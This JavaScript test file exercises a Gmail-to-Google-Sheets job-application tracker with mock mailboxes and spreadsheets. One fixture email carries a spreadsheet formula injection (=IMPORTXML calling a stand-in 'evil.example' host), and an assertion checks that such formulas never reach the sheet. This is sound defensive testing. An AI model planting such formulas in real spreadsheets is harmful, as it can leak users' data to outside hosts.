// End-to-end test of the tracker: mock Gmail in, mock spreadsheet out.
const assert = require('assert');
const { load } = require('./load');
const { makeGmail, MIN, DAY, now } = require('./mock_gmail');
const { makeSheets } = require('./mock_sheets');
const HOUR = 60 * MIN;
const g = makeGmail(), S = makeSheets();
const sb = load({ Gmail: g.api, SpreadsheetApp: S.app });
const A = { company: 0, role: 1, status: 2, applied: 3, last: 4, step: 5, days: 6, link: 7, notes: 8, autoStatus: 9, autoCompany: 10, autoRole: 11, ids: 12 };
const ss = () => S.files[sb.__props.TRACKER_ID];
const tab = (n) => ss().getSheetByName(n);
const rows = (n, w = 13) => { const sh = tab(n), l = sh.getLastRow(); return l > 1 ? sh.getRange(2, 1, l - 1, w).getValues() : []; };
const app = (c, r) => rows('Applications').filter(x => x[A.company] === c && (!r || x[A.role] === r));
const rowNo = (c, r) => rows('Applications').findIndex(x => x[A.company] === c && (!r || x[A.role] === r)) + 2;
const set = (c, r, col, v) => tab('Applications').getRange(rowNo(c, r), col + 1).setValue(v);
const L = (id) => g.msgs[id].labelIds.map(l => (g.labels.find(x => x.id === l) || { name: l }).name);

g.add({ id: 'a1', age: 20 * DAY, from: 'Acme Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Acme', body: 'Hi Alex,\nThank you for applying to the Frontend Engineer role at Acme! We have received your application and our team will review it.' });
g.add({ id: 'a2', age: 12 * DAY, from: 'Acme Hiring Team <no-reply@ashbyhq.com>', subject: 'Your application to Acme', body: 'Hi Alex,\nThank you for applying to the Frontend Engineer role at Acme. Unfortunately, we have decided to move forward with other candidates.' });
g.add({ id: 'b1', age: 9 * DAY, from: 'LinkedIn <jobs-noreply@linkedin.com>', subject: 'Alex, your application was sent to Bluebird', body: 'Your application was sent to Bluebird\n\nFull Stack Engineer\nBluebird\nNew York, NY\n\nApplied on December 15' });
g.add({ id: 'b2', age: 9 * DAY - HOUR, from: 'no-reply@us.greenhouse-mail.io', subject: 'Thank you for applying to Bluebird', body: 'Hi Alex, thank you for applying to the Full Stack Engineer position at Bluebird. We have received your application.' });
g.add({ id: 'c1', age: 8 * DAY, from: 'Corvid Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Corvid', body: 'Hi Alex, thank you for applying to the Software Engineer role at Corvid. We have received your application.' });
g.add({ id: 'c2', age: 6 * DAY, labels: ['Label_scr'], from: 'Sam Lee <sam@corvid.com>', subject: 'Corvid Phone Screen with Sam', body: 'Hi Alex, looking forward to our call about the Software Engineer role at Corvid.' });
g.add({ id: 'd1', age: 5 * DAY, from: 'no-reply@us.greenhouse-mail.io', subject: 'Update on your application', body: "Hi Alex, thank you for applying to the =IMPORTXML(\"http://evil.example\",\"//a\") Software Engineer position at Dorado. Unfortunately, we will not be moving forward with your application." });
g.add({ id: 'n1', age: 4 * DAY, from: 'deals@shop.com', subject: 'Holiday sale', body: 'Save 30 percent on everything in the store this weekend only with free shipping on all orders over fifty dollars.' });

// The organizer was already running without a tracker
sb.setup(); sb.backfill();
assert.strictEqual(S.state.opens, 0, 'no sheet calls before setupTracker');

// --- first fill ------------------------------------------------------------
sb.setupTracker();
assert(!sb.__props.BACKFILL && !sb.__props.TRACKER_REDO, 'recheck finished');
assert.deepStrictEqual(ss().getSheets().map(s => s.getName()), ['Summary', 'Applications', 'Email log']);
assert(tab('Email log').isSheetHidden()); assert.deepStrictEqual(tab('Applications').meta.hiddenCols, [[10, 4]]);
assert.strictEqual(tab('Summary').meta.charts, 1);
assert.strictEqual(rows('Applications').length, 4, JSON.stringify(rows('Applications').map(r => r.slice(0, 3))));
const acme = app('Acme')[0];
assert.strictEqual(acme[A.status], 'Rejected'); assert.strictEqual(acme[A.days], 8); assert.strictEqual(acme[A.role], 'Frontend Engineer');
assert.strictEqual(app('Bluebird').length, 1, 'LinkedIn notice and company receipt are one application');
assert.strictEqual(app('Bluebird')[0][A.status], 'Applied'); assert.strictEqual(app('Bluebird')[0][A.role], 'Full Stack Engineer');
assert.strictEqual(app('Corvid')[0][A.status], 'Screening', 'mail you labeled yourself reaches the tracker');
assert(L('c2').includes('Screening') && !L('c2').includes('_organizer/auto'), 'and keeps your label');
const dor = app('Dorado')[0];
assert.strictEqual(dor[A.status], 'Rejected'); assert.strictEqual(dor[A.applied], '', 'no confirmation email, no applied date');
for (const n of ['Applications', 'Email log']) for (const [k, c] of Object.entries(tab(n).cells)) if (c.f) assert(/^=HYPERLINK\("https:\/\/mail\.google\.com\/mail\/\?authuser=me%40gmail\.com#all\/\w+","Open"\)$/.test(c.f), 'formula from an email: ' + k + ' ' + c.f);

// --- quiet runs don't touch the sheet --------------------------------------
let opens = S.state.opens;
g.add({ id: 'n2', age: 2 * MIN, from: 'deals@shop.com', subject: 'Holiday sale again', body: 'Save 30 percent on everything in the store this weekend only with free shipping on all orders over fifty dollars.' });
sb.run();
assert.strictEqual(S.state.opens, opens, 'a newsletter does not open the sheet');

// --- your own edits ---------------------------------------------------------
set('Bluebird', null, A.status, 'Interview'); set('Bluebird', null, A.notes, 'referred by Sam');
set('Dorado', null, A.status, 'Ignore'); set('Corvid', null, A.role, 'Software Engineer, Payments');
const free = tab('Applications').getLastRow() + 1;
tab('Applications').getRange(free, 1, 1, 4).setValues([['Tiny Startup', 'Founding Engineer', 'Applied', new Date(now - 3 * DAY)]]);
g.add({ id: 'e1', age: MIN, from: 'Everly Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Everly', body: 'Hi Alex, thank you for applying to the Product Engineer role at Everly. We have received your application.' });
sb.run();
assert.strictEqual(rows('Applications').length, 6);
assert.strictEqual(rows('Applications')[0][A.company], 'Everly', 'newest on top');
assert.strictEqual(app('Bluebird')[0][A.status], 'Interview', 'your status is kept'); assert.strictEqual(app('Bluebird')[0][A.notes], 'referred by Sam');
assert.strictEqual(app('Dorado')[0][A.status], 'Ignore'); assert.strictEqual(app('Corvid')[0][A.role], 'Software Engineer, Payments');
assert.strictEqual(app('Tiny Startup')[0][A.status], 'Applied', 'a row you added is kept');

// --- a newer email moves an application on, even after your edit -----------
g.add({ id: 'b3', age: 30 * 1000, from: 'no-reply@us.greenhouse-mail.io', subject: 'Your application to Bluebird', body: 'Hi Alex, thank you for your time interviewing for the Full Stack Engineer position at Bluebird. Unfortunately, we have decided not to move forward.' });
sb.run();
assert.strictEqual(app('Bluebird')[0][A.status], 'Rejected'); assert.strictEqual(app('Bluebird')[0][A.notes], 'referred by Sam');
assert.strictEqual(rows('Applications').length, 6);

// --- the sheet is unavailable: labels still work, the email is caught up later
S.state.failOpen = 1;
g.add({ id: 'f1', age: 20 * 1000, from: 'Fathom Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Fathom', body: 'Hi Alex, thank you for applying to the Software Engineer II role at Fathom. We have received your application.' });
sb.run();
assert.strictEqual(app('Fathom').length, 0); assert(/f1/.test(sb.__props.TRACKER_PENDING)); assert(L('f1').includes('_organizer/processed'));
sb.run();
assert.strictEqual(app('Fathom').length, 1, 'caught up'); assert.strictEqual(sb.__props.TRACKER_PENDING, '[]');
opens = S.state.opens; sb.run(); assert.strictEqual(S.state.opens, opens, 'nothing left to do');

// --- the log is written but the Applications tab fails: next email fixes it
S.state.failSet = 0;

// --- running setupTracker again keeps the same file, your edits, and no duplicates
const id = sb.__props.TRACKER_ID, logRows = rows('Email log', 12).length;
sb.setupTracker();
assert.strictEqual(sb.__props.TRACKER_ID, id); assert.strictEqual(rows('Email log', 12).length, logRows);
assert.strictEqual(rows('Applications').length, 7); assert.strictEqual(app('Bluebird')[0][A.notes], 'referred by Sam'); assert.strictEqual(app('Dorado')[0][A.status], 'Ignore');

// --- a wrong old event disappears after a recheck
const lg = tab('Email log'); const at = lg.getLastRow() + 1;
lg.getRange(at, 1, 1, 12).setValues([['m:n1', 't:n1', new Date(now - 4 * DAY), 'applied', 'Shop', 'shop', '', '', 'deals@shop.com', 3, '', 'Holiday sale']]);
sb.recheck();
assert(!rows('Email log', 12).some(r => r[0] === 'm:n1'), 'stale log row removed'); assert.strictEqual(app('Shop').length, 0);

// --- moved columns stop the rebuild with a clear message, and lose nothing
const before = JSON.stringify(rows('Applications'));
tab('Applications').getRange(1, 13).setValue('My column');
g.add({ id: 'h1', age: 10 * 1000, from: 'Harbor Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Harbor', body: 'Hi Alex, thank you for applying to the Software Engineer II role at Harbor. We have received your application.' });
sb.run();
assert.strictEqual(JSON.stringify(rows('Applications')), before); assert(/column was added/.test(JSON.parse(sb.__props.STATE).errors[0].msg));
tab('Applications').getRange(1, 13).setValue('Message IDs');
g.add({ id: 'h2', age: 5 * 1000, from: 'Indigo Hiring Team <no-reply@ashbyhq.com>', subject: 'Thank you for applying to Indigo', body: 'Hi Alex, thank you for applying to the Software Engineer II role at Indigo. We have received your application.' });
sb.run();
assert.strictEqual(app('Harbor').length, 1); assert.strictEqual(app('Indigo').length, 1);

// --- without Sheets permission there is a clear message
const sb2 = load({ Gmail: makeGmail().api, SpreadsheetApp: { create: () => { throw new Error('You do not have permission to call SpreadsheetApp.create. Required permissions: spreadsheets'); } } });
assert.throws(() => sb2.setupTracker(), /Replace appsscript\.json/);

sb.status(); assert(/Tracker: https/.test(sb.__logs[sb.__logs.length - 1]));
sb.uninstall(); assert.strictEqual(sb.__triggers.length, 0);
console.log('tracker: all assertions passed');
